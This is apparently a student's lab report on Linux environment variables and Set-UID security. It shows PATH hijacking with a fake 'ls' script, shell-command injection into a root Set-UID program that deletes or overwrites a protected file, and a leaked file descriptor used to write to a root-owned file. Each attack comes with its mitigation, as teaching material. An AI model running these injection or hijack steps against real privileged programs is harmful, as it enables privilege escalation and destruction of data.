# Lab Report

## Question 1 – Tasks 1 to 6

## Task 1 - Manipulating Environment Variables in Bash

**Objective:** Understand how to inspect, set, and unset environment variables using built-in Bash commands, and to confirm that the default user shell is Bash.

1. Verify which shell system uses for the current user by inspecting the `/etc/passwd` file:

```sh
cat /etc/passwd | grep bash
```

Output:

```sh
root:x:0:0:root:/root:/bin/bash
seed:x:1000:1000:SEED,,,:/home/seed:/bin/bash
```

2. Run the following command in the terminal to view the current environment variables:

```sh
env
```

3. Use the `printenv` command or `env | grep VAR_NAME` to filter specific variables of interest. For example:

```sh
env | grep PWD      # Shows the current working directory
env | grep SHELL   # Shows the current shell
env | grep HOME   # Shows the user's home directory
```

4. Use Bash's built-in unset command to remove the `SHLVL` variable.

```sh
unset SHLVL
```

5. Use export to create an environment variable.

```sh
export MY_VAR="test_var"
```

**Conclusion:** The system uses Bash as the default shell for the seed user. `unset` removes a variable from the environment and `export` sets or updates a variable. Both export and unset are Bash built-ins.

## Task 2: Passing Environment Variables from Parent Process to Child Process

**Objective:** Verify whether a child process created by `fork()` inherits the parent process environment (via environ array).

1. First compile the file provided `myprintenv.c`
2. Run and save child output

```sh
./myprintenv > file1
```

3. Modify the program by commenting the `printenv()` in the child case and uncomment the parent case.

4. Compile, run and save parent output

```sh
./myprintenv > file2
```

5. Compare the two outputs

```sh
diff file1 file2
```

After running the diff command it reports no differences, so both file1, the child output, and file2, the parent output, contain the same list of environment variables.

**Conclusion**: After `fork()`, the child process receives a copy of the parent’s environment. Immediately after the fork, parent and child see the same environment variables. This demonstrates that environment variables are part of the process state duplicated by `fork()`.

| Function   | Creates new process? | Replaces program? | Environment source           |
| ---------- | -------------------- | ----------------- | ---------------------------- |
| `fork()`   | yes                  | no                | Copied from parent           |
| `execve()` | no                   | yes               | Passed via `envp`            |
| `execl()`  | no                   | yes               | Uses current `environ`       |
| `system()` | yes (via fork)       | yes (via execl)   | Inherited through both steps |

## Task 3: Environment variables and execve()

**Objective:** Investigate how environment variables are passed to a new program executed with `execve()`: compare calling `execve()` with a `NULL` environment pointer vs environ.

1. Compile and run the `myenv.c` program with `envp == NULL`
2. Modify `myenv.c`: replace the `NULL` parameter with environ in the `execve()` call
3. Compile and run the program with `envp == environ`

Comparing the output between the two variants, we can see that when `execve()` is invoked with a `NULL` envp pointer, the executed program (`/usr/bin/env`) prints no environment variables, and when `execve()` is invoked with environ, the executed program prints the calling process’s environment variables.

**Conclusion:** The environment of a program executed via `execve()` is completely determined by the envp argument passed to `execve()`. Passing environ forwards the caller’s environment, passing `NULL` results in an empty environment for the new program.

**Note:**
execve signature: `execve(const char *path, char *const _Nullable argv[], char *const _Nullable envp[]);`

## Task 4: Environment Variables and System()

**Objective:** Determine how environment variables are propagated when a program invokes `system()` - confirm whether the executed command (`/usr/bin/env`) receives the calling process’s environment.

1. Create a file, for example, `mysystem.c` with the code below:

```c
#include <stdio.h>
#include <stdlib.h>
int main() {
    system("/usr/bin/env");
    return 0 ;
}
```

2. Compile and run the program

The program outputs the environment variables of the calling process. If we set a new environment variable, for example, using export, and running again the program, we can see that the variable now shows as part of the environment variables.

**Conclusion:** The `system()` function results in the executed command running under `/bin/sh`, and that shell inherits the caller’s environment. Therefore commands invoked via `system()` receive the same environment variables as the calling process.

## Task 5: Inheritance of Environmental Variables by Set-UID Programs

**Objective:** To determine whether a Set-UID program (owned by root) inherits environment variables from the invoking user’s shell environment - specifically `PATH`, `LD_LIBRARY_PATH`, and a custom variable (`MYVAR`).

1. First create and compile the `foo.c` program that prints all environment variables.
2. Change the file owner to root and set the Set-UID bit:

```sh
sudo chown root:root foo
sudo chmod 4755 foo
```

3. Export the following environment variables in the shell:

```sh
export PATH="/custom/path:$PATH"
export LD_LIBRARY_PATH="/custom/lib"
export MYVAR="this_is_my_custom_var"
```

4. Execute the program

After checking the output, we can see that `MYVAR=this_is_my_custom_var` is present, `PATH=/custom/path:..` is present but the `LD_LIBRARY_PATH=/custom/lib` is not present.

**Conclusion:** Set-UID programs inherit environment variables like the custom variable, `MYVAR`, but the dynamic linker removes security-sensitive variables, like the `LD_LIBRARY_PATH`, to prevent library injection.

**Note:** difference between normal and Set-UID executables.
Created two executables: foo → normal executable, runs with your user privileges and foo_root → Set-UID root executable, runs with root privileges. After setting two environment variables in the shell before running the programs:

```sh
$ export LD_LIBRARY_PATH="/tmp/mylibs"
$ export MYVAR="hello"

$ gcc foo -o foo
$ gcc foo -o foo_root

$ sudo chown root foo_root
$ sudo chmod 4755 foo_root
```

We can see that, after executing `./foo` and `./foo_root` we can observe these outputs:

```sh
$ ./foo | grep LD_LIB
LD_LIBRARY_PATH=/tmp/mylibs
$ ./foo_root | grep LD_LIB
(no output)
$ ./foo | grep MY
MYVAR=hello
$ ./foo_root | grep MY
MYVAR=hello
```

So, a normal user process (`foo`) inherits all environment variables from the shell, but the Set-UID program (`foo_root`) runs with elevated privileges, for security reasons.

## Task 6: The Path Environment Variable and Set-UID Programs

**Objective:** Study how environment variables, especially PATH, affect the behavior of Set-UID programs that invoke system commands via `system()`.
Demonstrate that using relative paths in `system()` makes a Set-UID program vulnerable to executing unintended binaries, and explain why modern shells mitigate this behavior.

1. Create a file, for example, mycode.c, with the code below:

```sh
int main() { 
    system("ls"); 
    return 0; 
}
```

2. Compile the program and make it Set-UID root with:

```sh
gcc mycode.c -o mycode
sudo chown root mycode
sudo chmod 4755 mycode
```

3. Create a fake ls executable in a different directory to simulate how a malicious binary might be run when PATH is modified.

```sh
mkdir ~/fakebin # Create a directory
cat > ~/fakebin/ls <<'EOF'
echo "Malicious code from $PWD executed by $(whoami)" # Content of the file ls that will print the current directory and the current user
EOF
chmod +x ~/fakebin/ls # Make it executable
```

4. Run the program with default environment.

Output: normal directory listing from `/bin/ls` (can be seen in the printscreen).

5. Modify the PATH variable to prioritize `~/fakebin`:

```sh
export PATH=/home/seed/fakebin:$PATH
env | grep PATH
```

Output: shows `/home/seed/fakebin` at the beginning of PATH (can be seen in the printscreen).

![Lab Report — Environment variables output](./docs/images/logbook4/fakebin.png)

6. Run the Set-UID program again

Output: Malicious code from `/home/seed/Desktop/test` executed by seed
The “fake” ls script is executed instead of the real `/bin/ls`, proving the effect of PATH manipulation.

7. Use a different shell program, zsh, and verify the results.
   When `/bin/sh` points to dash, the fake ls runs with user privileges (`whoami -> seed`).
   When `/bin/sh` is temporarily linked to zsh, which lacks this protection, the same code runs with elevated privileges (`whoami -> root`).

Why can we attack this type of programs:

- `system()` invokes `ls` (a relative path) using the caller's environment, which then searches PATH to find the executable.
- In Set-UID programs, this means untrusted environment variables like PATH can influence which executable the shell runs.
- Dash and bash include security checks: when a process is Set-UID, they ignore environment variables that could affect command resolution.
- Other shells (e.g., zsh) may lack such safeguards, allowing unintended privilege if relative paths are used.

**Conclusion:** Using relative paths such as “ls” in a Set-UID program is insecure because the executed command depends on the PATH environment variable, which a user can modify. Modern shells mitigate this by ignoring PATH for Set-UID invocations, but secure programs must always use absolute paths (e.g., “`/bin/ls`”) and avoid `system()` in privileged code.

## Question 2 – Task 8: Invoking External Programs Using system() versus execve()

### Step 1: Exploiting system() to Modify or Delete Protected Files

1. Create a Protected File
   As root, create a file that is only readable by root:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ sudo bash -c "echo 'TOP SECRET DATA' > /root/.secret.txt"
[10/12/25]seed@VM:~/.../Labsetup$ sudo chown root:root /root/.secret.txt
[10/12/25]seed@VM:~/.../Labsetup$ sudo chmod 600 /root/.secret.txt
```

The seed user cannot read or modify this file directly:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ cat /root/.secret.txt
cat: /root/.secret.txt: Permission denied
```

2. Compile and Set Up the Vulnerable Program

Compile `catall.c` and configure it as a Set-UID root executable

```sh
[10/12/25]seed@VM:~/.../Labsetup$ gcc catall.c -o catall
[10/12/25]seed@VM:~/.../Labsetup$ sudo chown root catall
[10/12/25]seed@VM:~/.../Labsetup$ sudo chmod 4755 catall  # Set-UID bit enabled
```

3. Verify Normal Operation

As the seed user, use catall to read the protected file:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ./catall /root/.secret.txt
TOP SECRET DATA
```

This works because the program runs as root due to the Set-UID bit.

4. Exploit Command Injection via `system()`

Because `system()` passes the command string to a shell, we can inject additional commands using shell metacharacters.

Example 1: Delete the secret file

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ./catall "/etc/passwd; rm -f /root/.secret.txt"
```

Now the file is gone:

```sh
./catall /root/.secret.txt
/bin/cat: /root/.secret.txt: No such file or directory
```

### Example 2: Overwrite the secret file

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ./catall "/etc/passwd; echo 'OWNED BY SEED' > /root/.secret.txt"
```

Even though the first part (`/bin/cat` `/etc/passwd`) executes normally, the shell also runs the second command, overwriting the protected file—despite seed having no write access.

Verify:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ./catall /root/.secret.txt
OWNED BY SEED
```

Other injection techniques:

- file || malicious_cmd → runs if the first command fails
- file && malicious_cmd → runs if the first succeeds
- Command substitution: ./catall '$(rm /root/.secret.txt)'

Why this works: The `system()` call constructs a string like `/bin/cat` `/etc/passwd` `;` `rm ...` and passes it to `/bin/sh -c`, which parses and executes all commands in the string — with root privileges.

Thus, Bob (the attacker) can not only read but also delete or even modify any file on the system, violating the intended security policy.

### Step 2: Switching to execve() — Mitigating the Vulnerability

Now, comment out system(command); and uncomment `execve(v[0], v, NULL);`. Recompile and reapply Set-UID permissions and attempt the same attack:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ./catall "/etc/passwd; rm -f /root/.secret.txt"

/bin/cat: '/etc/passwd; rm -f /root/.secret.txt': No such file or directory
```

Explanation:
`execve()` treats the entire string "`/etc/passwd; rm ...`" as a single filename argument to `/bin/cat`. Since no file with that exact name exists, cat fails. No shell is invoked, so metacharacters like `;` are not interpreted — they are treated as literal characters in the filename.

Therefore, command injection is impossible with `execve()`, and the system’s integrity is preserved.

**Conclusion**

- `system()` is unsafe in Set-UID programs because it delegates execution to a shell, enabling arbitrary command injection.
- `execve()` is safe in this context because it bypasses the shell and executes only the intended binary with strictly controlled arguments.
- This task demonstrates why privileged programs must avoid shell invocation and prefer direct system calls like `execve()` to prevent privilege escalation and unintended side effects.

| Feature                              |             system() | execve() |
| ------------------------------------ | -------------------: | -------: |
| Invokes shell (/bin/sh)              |                  Yes |       No |
| Uses PATH automatically              |                  Yes |       No |
| Supports pipes, redirection, ;, etc. |                  Yes |       No |
| Susceptible to command injection     |                  Yes |       No |
| Directly replaces current process    | (runs child process) |      Yes |
| Recommended for Set-UID programs     |                   No |      Yes |

## Question 3 – Task 9: Capability Leaking

**Objective:** Demonstrate how a Set-UID root program suffering from capability leaking allows an unprivileged user (seed) to write to `/etc/zzz`, even after the program calls `setuid(getuid())` to drop root privileges.

## Environment Setup

Create the target file `/etc/zzz` (as root)

```sh
[10/12/25]seed@VM:~/.../Labsetup$ sudo sh -c "echo 'original content' > /etc/zzz"
[10/12/25]seed@VM:~/.../Labsetup$ sudo chown root:root /etc/zzz
[10/12/25]seed@VM:~/.../Labsetup$ sudo chmod 0644 /etc/zzz
```

Verify permissions:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ ls -l /etc/zzz
-rw-r--r-- 1 root root 17 Oct 12 11:23 /etc/zzz
```

Notice that the seed user only has read permissions for `/etc/zzz`:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ cat /etc/zzz
original content
[10/12/25]seed@VM:~/.../Labsetup$ echo "test" >> /etc/zzz
bash: /etc/zzz: Permission denied
```

Compile `cap_leak.c` and set as Set-UID root:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ gcc cap_leak.c -o cap_leak
[10/12/25]seed@VM:~/.../Labsetup$ sudo chown root cap_leak
[10/12/25]seed@VM:~/.../Labsetup$ sudo chmod 4755 cap_leak
```

## Execution Evidence

Run as the seed user:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ sudo cat /etc/zzz
original content
[10/12/25]seed@VM:~/.../Labsetup$ ./cap_leak
fd is 3
$ whoami
seed
$ echo "PWNED BY SEED" >&3
$ exit
```

Check the file contents:

```sh
[10/12/25]seed@VM:~/.../Labsetup$ cat /etc/zzz
original content
PWNED BY SEED
```

![Capability leak — shell writing to fd 3](./docs/images/logbook4/cap_leak.png)

The unprivileged user successfully appended data to a root-owned system file.

## Technical Explanation

Starting by explaining what Capability leaking is, it refers to a security vulnerability that occurs when a privileged process (like Set-UID root program) obtains a sensitive resource (file descriptor in this case) while running with elevated privileges but neglects to release or close the resource before permanently dropping those privileges via `setuid()`.

The kernel does not immediately remove access to the already open resources with elevated rights, even after the process's user ID becomes unprivileged. This happens because, in Unix-like systems, access control checks are only carried out when a file is opened, not at each read or write operation that follows.

In this specific case, the Set-UID root executable compiled from `cap_leak.c` opens `/etc/zzz` with `fd = open("/etc/zzz", O_RDWR | O_APPEND);` while still running as root. Since the file is owned by root and has permissions 0644 (rw-r--r-), only root can open it for writing, so the `open()` call succeeds and returns file descriptor 3. Immediately afterward, the program calls `setuid(getuid())`, which permanently changes all user IDs to those of the unprivileged caller (seed). However, this call does not close any open file descriptors. The program then executes `/bin/sh` via `execve()`, which inherits all open file descriptors from its parent, including the still-valid, writable FD 3.

As a result, the spawned shell, although running as seed, can write to `/etc/zzz` by redirecting output to file descriptor 3 (e.g., `echo "PWNED BY SEED" >&3`). This bypasses the file’s permission restrictions entirely, because the kernel trusts the already-established file descriptor.

This exploit works precisely because:

- `open()` performed the permission check once, at privilege elevation;
- `write()` operations on an existing file descriptor do not revalidate permissions;
- `setuid()` changes identity but does not close any open file descriptors.

As a result, the ability to modify a root-owned file persists, unintentionally carried over, into the unprivileged execution context, which violates the Principle of Least Privilege that says: A process should operate with the minimum set of privileges necessary to complete its task—and no more.

## Mitigation measures

Moving on to the mitigation measures, there are several of them that prevent capability leaking in Set-UID programs.

First, any file descriptors opened while running as root must be explicitly closed using `close(fd)` before calling `setuid()` to drop privileges. An open file descriptor is still functional even after the process loses privileges because the kernel allows access at the time of `open()` and does not revalidate rights on future I/O operations. Not closing such descriptors allows them to be inherited by any child process (such as a shell spawned via `execve()`), creating a dangerous capability leak.

Second, files should be only opened after privileges have been dropped, in other words `setuid()` has been used beforehand whenever possible. This ensures that the program respects the principle of the least privilege and eliminates the window during which elevated access could be captured and retained. If a file truly requires root access, it should be accessed, used, and closed entirely within the privileged phase, before any call to `setuid()`, to prevent capability leaking.

#### Some worth noting mitigation measures that do not apply to file descriptor leaking but to linux kernel leaking capabilities:

Use of libcap library, a standard userspace interface to linux capabilities, to clearly manage and restrict a process’s capability set. When a Set-UID root program executes, it initially inherits all capabilities associated with root, even after the program calls `setuid()` to drop its elevated user ID and run as a normal user, some capabilities may persist. Libcap helps prevent kernel capability leaking in Set-UID programs by creating an empty capability set using `cap_init()` and then applying it via `cap_set_proc()`, which installs a specified capability state onto the calling process (see code below), therefore a program can completely lose all capabilities, ensuring that no residual privileges remain after privilege dropping via `setuid()`.

```c
#include <sys/capability.h>
cap_t caps = cap_init();        // Create empty capability set
cap_set_proc(caps);             // Apply it to current process
cap_free(caps);                 // Free allocated memory
```

The use of the system call `prctl(PR_SET_KEEPCAPS, 0)` addresses this problem too. This mechanism is used to control whether a process retains its capabilities after changing its user ID (via `setuid()`). When the second argument is 0 the process does not keep capabilities, if it is 1, the process loses root UID when becoming a normal user, but retains capabilities. By default, Linux drops all capabilities when a process with UID 0 calls `setuid()` to switch to a non-zero UID. That said, if a program has previously called `prctl(PR_SET_KEEPCAPS, 1)`, this default behavior is overridden, and the process keeps its full capability set despite no longer being root.

These mitigation measures are specifically designed to prevent kernel-level capability leaking, in other words unintended retention of Linux capabilities after dropping root UID using setuid. However the vulnerability described in this task arises from a file descriptor leak. As presented before the kernel only does access control at the time of `open()`, subsequent writes or reads through the inherited file descriptor do not require any Linux capabilities or elevated privileges. Therefore, even if all kernel capabilities are explicitly cleared using libcap or prctl, the exploit still succeeds, since the damage is done at the moment the file is opened:

```sh
sudo apt install libcap-dev
gcc cap_leak_modified.c -o cap_leak_modified -lcap
sudo chown root cap_leak_modified
sudo chmod 4755 cap_leak_modified
./cap_leak_modified
fd is 3
$ whoami
seed
$ echo "PWNED BY SEED" >&3
$ exit
cat /etc/zzz
original content
PWNED BY SEED
PWNED BY SEED

```

#### Context: cap_leak_modified.c

```c
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/capability.h>
#include <sys/prctl.h>

void main() {
    int fd;
    char *v[2];

    // Open the protected file while still root
    fd = open("/etc/zzz", O_RDWR | O_APPEND);
    if (fd == -1) {
        printf("Cannot open /etc/zzz\n");
        exit(0);
    }
    printf("fd is %d\n", fd);

    // Apply mitigations for KERNEL capability leaking
    prctl(PR_SET_KEEPCAPS, 0);        // Ensure capabilities are dropped on setuid()
    cap_t caps = cap_init();          // Create empty capability set
    cap_set_proc(caps);               // Drop all kernel capabilities NOW
    cap_free(caps);

    // Drop UID privileges
    setuid(getuid());

    // Spawn shell (inherits fd)
    v[0] = "/bin/sh";
    v[1] = NULL;
    execve(v[0], v, NULL);
}
```



### Practical recommendations for safely develop Set-UID programs

#### 1. Never rely solely on setuid() for security

The `setuid()` does not automatically clean up already-open privileged resources. Whenever you want to drop privileges, you must specifically audit and close all sensitive resources.

#### 2. Close all privileged file descriptors before calling setuid()

Any file opened while running as root must be closed immediately after use and before any call to `setuid()` or `execve()`. This prevents child processes (such as shells) from inheriting access to protected resources.

#### 3. Open files with the minimum required privilege

If a file does not require root access, open it after calling `setuid()`. If it requires root, open it, use it, and close it completely before dropping privileges. This minimizes the exposure window and adheres to the Principle of Least Privilege.

## Final Evidence and Conclusion

The seed user (unprivileged) successfully appended data to `/etc/zzz` (root-owned, mode 0644) using `echo "PWNED BY SEED" >&3` inside the spawned shell. This confirms that the file descriptor opened as root remained usable after privilege drop.

The principal flaw in cap_leak.c is not closing the file descriptor before calling `setuid()`. `setuid()` does not revoke already-held capabilities like open file descriptors. This is a classic capability leak. Secure Set-UID programs must explicitly close or restrict privileged resources before dropping privileges. Dropping privileges is different from dropping capabilities. The recommendation is to always clean up resources before handing control to the user.
